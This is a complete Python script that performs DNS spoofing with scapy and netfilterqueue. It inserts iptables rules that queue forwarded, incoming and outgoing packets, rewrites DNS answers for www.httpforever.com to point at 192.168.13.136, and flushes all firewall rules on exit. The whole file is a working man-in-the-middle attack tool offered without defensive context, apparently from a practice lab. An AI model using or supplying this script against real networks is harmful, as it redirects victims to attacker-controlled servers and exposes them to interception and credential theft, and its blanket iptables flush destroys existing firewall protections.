#!/usr/bin/env python3

import scapy.all as scapy
import netfilterqueue
import subprocess

def process_packet(packet):
    scapy_packet = scapy.IP(packet.get_payload())

    if scapy.DNSRR in scapy_packet:
        qname = scapy_packet[scapy.DNSQR].qname
        if b"www.httpforever.com" in qname:
            print(f'[+] Spoofing {qname}')
            answer = scapy.DNSRR(rrname=qname, rdata='192.168.13.136')
            scapy_packet[scapy.DNS].an = answer
            scapy_packet[scapy.DNS].ancount = 1

            del scapy_packet[scapy.IP].len
            del scapy_packet[scapy.IP].chksum
            del scapy_packet[scapy.UDP].len
            del scapy_packet[scapy.UDP].chksum

            scapy_packet.show()
            packet.set_payload(bytes(scapy_packet))

    packet.accept()

def set_tables():
    print(f'[+] Setting tables...')
    subprocess.call(['iptables', '-I', 'FORWARD', '-j', 'NFQUEUE', '--queue-num', '0'])
    subprocess.call(['iptables', '-I', 'OUTPUT', '-j', 'NFQUEUE', '--queue-num', '0'])
    subprocess.call(['iptables', '-I', 'INPUT', '-j', 'NFQUEUE', '--queue-num', '0'])

def restore_tables():
    print(f'[+] Restoring tables...')
    subprocess.call(['iptables', '--flush'])

if __name__ == "__main__":
    set_tables()
    try:
        queue = netfilterqueue.NetfilterQueue()
        queue.bind(0, process_packet)
        queue.run()
    except KeyboardInterrupt:
        restore_tables()
    finally:
        restore_tables()